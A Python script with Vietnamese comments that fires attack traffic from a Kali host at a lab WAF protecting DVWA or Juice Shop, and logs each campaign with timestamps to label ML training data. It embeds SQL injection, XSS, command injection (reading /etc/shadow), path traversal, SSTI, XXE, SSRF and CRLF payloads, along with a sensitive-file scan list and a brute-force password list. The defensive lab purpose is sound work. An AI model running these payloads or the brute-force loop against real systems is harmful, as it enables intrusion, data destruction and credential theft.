#!/usr/bin/env python3
"""Sinh traffic tấn công TỪ KALI (192.168.148.129) vào WAF, kèm log campaign để gán nhãn.

Chỉ dùng trong lab của bạn (DVWA/Juice Shop sau WAF Ubuntu). Không nhắm vào hệ thống không được phép.

Vì script chạy trên Kali, mọi request tới WAF có source IP = IP Kali, nên dashboard hiển thị
192.168.148.129 thay vì IP victim — bằng chứng rõ ràng khi bảo vệ đồ án.

Mỗi loại tấn công chạy thành một "campaign" (có mốc start/end + attacker_ip) và được ghi vào
campaigns.jsonl. Sau đó trên máy WAF dùng RESULT/integration/label_capture.py để biến capture của
ML + campaigns.jsonl thành CSV train (gán nhãn theo CỬA SỔ THỜI GIAN + IP Kali).

Ví dụ (trên Kali):
  python3 run_attacks.py --app dvwa  --target http://192.168.148.128:8081
  python3 run_attacks.py --app juice --target http://192.168.148.128:3001 --types sqli,xss,bruteforce
  python3 run_attacks.py --app dvwa  --target http://192.168.148.128:8081 --dry-run   # xem kế hoạch, không gửi
"""
from __future__ import annotations

import argparse
import json
import socket
import sys
import time
from pathlib import Path
from urllib.parse import quote

# --- payload mẫu cho lab (nhỏ gọn, đại diện; thêm bớt tùy ý) ---
PAYLOADS = {
    "sqli": [
        "1' OR '1'='1", "1' OR 1=1-- -", "1' OR '1'='1'-- -", "' OR 1=1-- -",
        "1' UNION SELECT user,password FROM users-- -", "1' UNION SELECT NULL,@@version-- -",
        "1' AND SLEEP(3)-- -", "1' AND (SELECT 1 FROM (SELECT SLEEP(3))x)-- -",
        "1'; DROP TABLE users-- -", "1' ORDER BY 3-- -", "1' AND 1=2-- -",
        "1' AND extractvalue(1,concat(0x7e,version()))-- -", "admin'-- -", "admin' #",
        '" OR ""="', "1%' AND 1=1--", "1' WAITFOR DELAY '0:0:3'-- -",
        "1' UNION SELECT table_name FROM information_schema.tables-- -",
        "1' UNION SELECT NULL,NULL,NULL-- -", "1' OR 'x'='x'-- -",
    ],
    "xss": [
        "<script>alert(1)</script>", "<script>alert(document.cookie)</script>",
        "<img src=x onerror=alert(1)>", "<img src=x onerror=alert(document.cookie)>",
        "<svg/onload=alert(1)>", "<svg onload=alert(document.cookie)>",
        '"><script>alert(1)</script>', "javascript:alert(1)",
        "<body onload=alert(1)>", "<iframe src=javascript:alert(1)>",
        "<details open ontoggle=alert(1)>", "<input autofocus onfocus=alert(1)>",
        '<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">',
        '<a href="javascript:alert(1)">click</a>', "'><img src=1 onerror=prompt(1)>",
        "<script>fetch('//127.0.0.1')</script>",
    ],
    "cmdi": [
        "127.0.0.1;id", "127.0.0.1;whoami", "127.0.0.1 && id", "127.0.0.1 && cat /etc/passwd",
        "|whoami", "| id", "; uname -a", "$(id)", "127.0.0.1`id`", "; cat /etc/shadow",
        "127.0.0.1; sleep 3", "127.0.0.1 && ping -c 1 127.0.0.1", "; ls -la /",
        "127.0.0.1%0aid", "127.0.0.1\nid", "127.0.0.1;curl http://127.0.0.1:9999/",
        "127.0.0.1;cat /etc/hostname", "127.0.0.1 && echo pwned",
    ],
    "path_traversal": [
        "../../../../etc/passwd", "....//....//....//etc/passwd", "/etc/passwd%00",
        "..%2f..%2f..%2f..%2fetc%2fpasswd", "../../../../../../windows/win.ini",
        "php://filter/convert.base64-encode/resource=index", "..\\..\\..\\windows\\win.ini",
        "..%5c..%5c..%5cwindows%5cwin.ini", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "..;/..;/..;/etc/passwd", "file:///etc/passwd", "C:\\Windows\\win.ini",
        "../../../../etc/shadow", "..%2F..%2F..%2F..%2Fetc%2Fhosts",
    ],
}
# Các họ injection khác (SSTI/NoSQLi/LDAP/CRLF/XXE/SSRF): model chưa có class riêng nên gộp nhãn
# "anomalous"; vẫn hữu ích để làm giàu lớp anomalous và cho hội đồng thấy WAF bắt được nhiều họ.
# Gửi qua param tìm kiếm chung của mỗi app. Bật bằng --types ...,extra
EXTRA_PAYLOADS = [
    "{{7*7}}", "${7*7}", "${{7*7}}", "#{7*7}", "<%= 7*7 %>", "{{config.items()}}",       # SSTI
    "{{''.__class__.__mro__[1].__subclasses__()}}",
    "' || '1'=='1", "[$ne]=1", "{\"$ne\":null}", "{\"$gt\":\"\"}", "admin'||'1'=='1",     # NoSQLi
    "*)(uid=*))(|(uid=*", "*)(|(objectclass=*))", "admin)(|(password=*)",                  # LDAP
    "%0d%0aSet-Cookie:injected=1", "%0d%0aLocation:http://evil",                           # CRLF
    "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",  # XXE
    "http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:22", "file:///etc/passwd",      # SSRF
]
# recon/scan -> nhãn "anomalous"
SCAN_PATHS = [
    "/.git/config", "/.git/HEAD", "/.env", "/.env.local", "/admin", "/phpmyadmin/",
    "/server-status", "/wp-login.php", "/wp-config.php.bak", "/config.php.bak", "/backup.zip",
    "/backup.sql", "/db.sql", "/.htaccess", "/ftp/", "/.svn/entries", "/shell.php",
    "/phpinfo.php", "/adminer.php", "/web.config", "/WEB-INF/web.xml", "/META-INF/",
    "/actuator/env", "/actuator/health", "/swagger-ui.html", "/v2/api-docs", "/swagger.json",
    "/openapi.json", "/graphql", "/console", "/debug", "/manager/html", "/jmx-console/",
    "/solr/", "/jenkins/", "/.aws/credentials", "/.DS_Store", "/crossdomain.xml",
    "/rest/admin/application-configuration", "/api/Users", "/api/Feedbacks", "/api/Challenges",
    "/api/SecurityQuestions", "/rest/user/whoami",
]
BF_USERS = {"dvwa": ["admin", "gordonb", "1337", "user"], "juice": ["admin@juice-sh.op", "jim@juice-sh.op"]}
BF_PASSWORDS = ["password", "123456", "admin", "letmein", "root", "password123", "abc123", "qwerty",
                "admin123", "welcome", "pass123", "changeme"]

# path tấn công cho từng app: (method, path, param, extra_query, body_kind)
# body_kind: None=GET query, "form"=POST form, "json_email"=POST JSON {"email","password"}
APPS = {
    "dvwa": {
        "sqli": [("GET", "/vulnerabilities/sqli/", "id", "&Submit=Submit", None),
                 ("GET", "/vulnerabilities/sqli_blind/", "id", "&Submit=Submit", None)],
        "xss": [("GET", "/vulnerabilities/xss_r/", "name", "", None)],
        "cmdi": [("POST", "/vulnerabilities/exec/", "ip", "", "form")],
        "path_traversal": [("GET", "/vulnerabilities/fi/", "page", "", None)],
    },
    "juice": {
        "sqli": [("GET", "/rest/products/search", "q", "", None)],
        "xss": [("GET", "/rest/products/search", "q", "", None)],
        "path_traversal": [("GET", "/rest/products/search", "q", "", None)],
    },
}
# param chung để bắn EXTRA_PAYLOADS (nhãn gộp "anomalous")
EXTRA_ENDPOINT = {"dvwa": ("/vulnerabilities/xss_r/", "name"), "juice": ("/rest/products/search", "q")}


def local_ip_for(host: str) -> str:
    """IP nguồn máy sẽ dùng để tới host (UDP, không mở kết nối thật)."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect((host, 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except OSError:
        return "0.0.0.0"


def build_requests(app: str, types: list[str]) -> list[tuple[str, str, str, str, str | None]]:
    """-> list[(label, method, path_with_query, body, content_type)]. Hàm thuần, không gửi mạng."""
    specs = APPS[app]
    out = []
    for label in types:
        if label in ("bruteforce", "anomalous", "extra"):
            continue  # xử lý riêng bên dưới
        for method, path, param, extra, kind in specs.get(label, []):
            for p in PAYLOADS[label]:
                if kind is None:  # GET query
                    out.append((label, "GET", f"{path}?{param}={quote(p, safe='')}{extra}", "", None))
                elif kind == "form":
                    out.append((label, "POST", path, f"{param}={quote(p, safe='')}{extra}",
                                "application/x-www-form-urlencoded"))
                elif kind == "json_email":
                    body = json.dumps({"email": p, "password": "x"})
                    out.append((label, "POST", path, body, "application/json"))
    if "anomalous" in types:
        out += [("anomalous", "GET", sp, "", None) for sp in SCAN_PATHS]
    if "extra" in types:  # SSTI/NoSQLi/LDAP/CRLF/XXE/SSRF -> gộp nhãn anomalous
        path, param = EXTRA_ENDPOINT[app]
        out += [("anomalous", "GET", f"{path}?{param}={quote(p, safe='')}", "", None) for p in EXTRA_PAYLOADS]
    return out


def build_bruteforce(app: str) -> list[tuple[str, str, str, str | None]]:
    """-> list[(method, path, body, content_type)] cho một loạt login sai."""
    out = []
    for user in BF_USERS[app]:
        for pw in BF_PASSWORDS:
            if app == "juice":
                out.append(("POST", "/rest/user/login", json.dumps({"email": user, "password": pw}),
                            "application/json"))
            else:  # DVWA login.php (token xử lý lúc gửi); gửi form để ML thấy POST login
                out.append(("POST", "/login.php",
                            f"username={quote(user)}&password={quote(pw)}&Login=Login", None))
    return out


def _campaign(label: str, app: str, target: str, attacker_ip: str, start: float, end: float) -> dict:
    return {"name": f"{label}_{app}_{int(start)}", "label": label, "tool": "run_attacks.py",
            "target": target, "attacker_ip": attacker_ip, "start": round(start, 3), "end": round(end, 3)}


def plan(app: str, types: list[str], target: str, attacker_ip: str):
    """Kế hoạch (thuần) để kiểm tra bằng --dry-run."""
    groups = {}
    for label, method, path, body, ct in build_requests(app, types):
        groups.setdefault(label, []).append((method, path, body, ct))
    if "bruteforce" in types:
        groups["bruteforce"] = [(m, p, b, c) for m, p, b, c in build_bruteforce(app)]
    return groups


def send(app, types, target, out_path, delay, attacker_ip, cookie=""):
    import requests  # chỉ cần khi gửi thật
    sess = requests.Session()
    if cookie:
        sess.headers["Cookie"] = cookie
    groups = plan(app, types, target, attacker_ip)
    campaigns, totals = [], {}
    for label, reqs in groups.items():
        start = time.time()
        sent = 0
        for method, path, body, ct in reqs:
            url = target.rstrip("/") + path
            headers = {"Content-Type": ct} if ct else {}
            try:
                if label == "bruteforce" and app == "dvwa":
                    _dvwa_login(sess, target, body)  # cần token + cookie
                elif method == "GET":
                    sess.get(url, timeout=8)
                else:
                    sess.post(url, data=body, headers=headers, timeout=8)
                sent += 1
            except requests.RequestException as e:
                print(f"  [!] {label} {path}: {e}", file=sys.stderr)
            time.sleep(delay)
        campaigns.append(_campaign(label, app, target, attacker_ip, start, time.time()))
        totals[label] = sent
        print(f"[*] {label}: gửi {sent} request")
    with open(out_path, "a", encoding="utf-8") as f:  # append: nhiều phiên dồn vào một file
        for c in campaigns:
            f.write(json.dumps(c, ensure_ascii=False) + "\n")
    print(f"[*] tổng: {totals}")
    print(f"[*] ghi {len(campaigns)} campaign -> {out_path}")


def _dvwa_login(sess, target, body):
    """DVWA cần user_token mỗi lần. Lấy token từ GET /login.php rồi POST kèm."""
    import re
    r = sess.get(target.rstrip("/") + "/login.php", timeout=8)
    m = re.search(r"name=['\"]user_token['\"][^>]*value=['\"]([^'\"]+)", r.text)
    data = body + (f"&user_token={m.group(1)}" if m else "")
    sess.post(target.rstrip("/") + "/login.php", data=data,
              headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=8)


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--app", choices=["dvwa", "juice"], required=True)
    ap.add_argument("--target", required=True, help="URL cổng WAF, vd http://192.168.148.128:8081")
    ap.add_argument("--types", default="sqli,xss,cmdi,path_traversal,anomalous",
                    help="Danh sách loại tấn công, cách nhau dấu phẩy. Bruteforce nên chạy riêng/cuối.")
    ap.add_argument("--out", default="campaigns.jsonl", help="File log campaign (append)")
    ap.add_argument("--delay", type=float, default=0.3, help="Giây nghỉ giữa các request")
    ap.add_argument("--cookie", default="", help="Cookie đã đăng nhập DVWA, vd 'PHPSESSID=...; security=low'")
    ap.add_argument("--dry-run", action="store_true", help="In kế hoạch, không gửi gì")
    a = ap.parse_args()

    types = [t.strip() for t in a.types.split(",") if t.strip()]
    bad = set(types) - (set(PAYLOADS) | {"anomalous", "extra", "bruteforce"})
    if bad:
        sys.exit(f"Loại không hỗ trợ: {sorted(bad)}")
    host = a.target.split("://", 1)[-1].split(":")[0].split("/")[0]
    attacker_ip = local_ip_for(host)

    groups = plan(a.app, types, a.target, attacker_ip)
    if a.dry_run:
        for label, reqs in groups.items():
            print(f"[{label}] {len(reqs)} request")
            for method, path, body, _ in reqs[:3]:
                print(f"    {method} {path}" + (f"   body={body}" if body else ""))
            if len(reqs) > 3:
                print(f"    ... (+{len(reqs) - 3})")
        print(f"\nattacker_ip (sẽ hiện trên dashboard) = {attacker_ip}")
        return
    print(f"[*] {a.app} <- {a.target}  attacker_ip={attacker_ip}  types={types}")
    if "bruteforce" in types:
        print("[!] bruteforce chạy cuối và giữ cửa sổ 60s/IP; nếu vừa chạy bruteforce, "
              "hãy chờ >60s hoặc restart ML trước khi chạy lại SQLi/XSS/CMDi.", file=sys.stderr)
    send(a.app, types, a.target, a.out, a.delay, attacker_ip, a.cookie)


def _selfcheck():
    """Chạy khi `python run_attacks.py --selftest`: kiểm tra plan hợp lệ, không cần mạng."""
    g = plan("dvwa", ["sqli", "xss", "cmdi", "path_traversal", "anomalous", "bruteforce"], "http://t:8081", "1.2.3.4")
    assert set(g) == {"sqli", "xss", "cmdi", "path_traversal", "anomalous", "bruteforce"}
    assert any("UNION" in body or "UNION" in path for _, path, body, _ in g["sqli"])  # payload có mặt
    assert all(" " not in path for _, path, _, _ in g["sqli"])  # GET đã URL-encode, không còn space thô
    assert g["cmdi"][0][0] == "POST" and g["cmdi"][0][3] is not None  # cmdi là POST form
    assert len(g["bruteforce"]) == len(BF_USERS["dvwa"]) * len(BF_PASSWORDS)
    gj = plan("juice", ["sqli"], "http://t:3001", "1.2.3.4")
    assert any("/rest/products/search" in path for _, path, _, _ in gj["sqli"])
    assert not any('"email"' in body for _, _, body, _ in gj["sqli"])  # không trộn login SQLi vào campaign payload
    ge = plan("dvwa", ["extra"], "http://t:8081", "1.2.3.4")  # extra gộp vào nhãn anomalous
    assert "extra" not in ge and len(ge["anomalous"]) == len(EXTRA_PAYLOADS)
    assert all(" " not in path for _, path, _, _ in ge["anomalous"])  # đã URL-encode
    c = _campaign("sqli", "dvwa", "http://t", "1.2.3.4", 10.0, 20.0)
    assert c["attacker_ip"] == "1.2.3.4" and c["start"] <= c["end"]
    print("selfcheck OK")


if __name__ == "__main__":
    try:
        sys.stdout.reconfigure(encoding="utf-8")  # tránh lỗi in chữ Việt trên console Windows
    except (AttributeError, ValueError):
        pass
    if "--selftest" in sys.argv:
        _selfcheck()
    else:
        main()
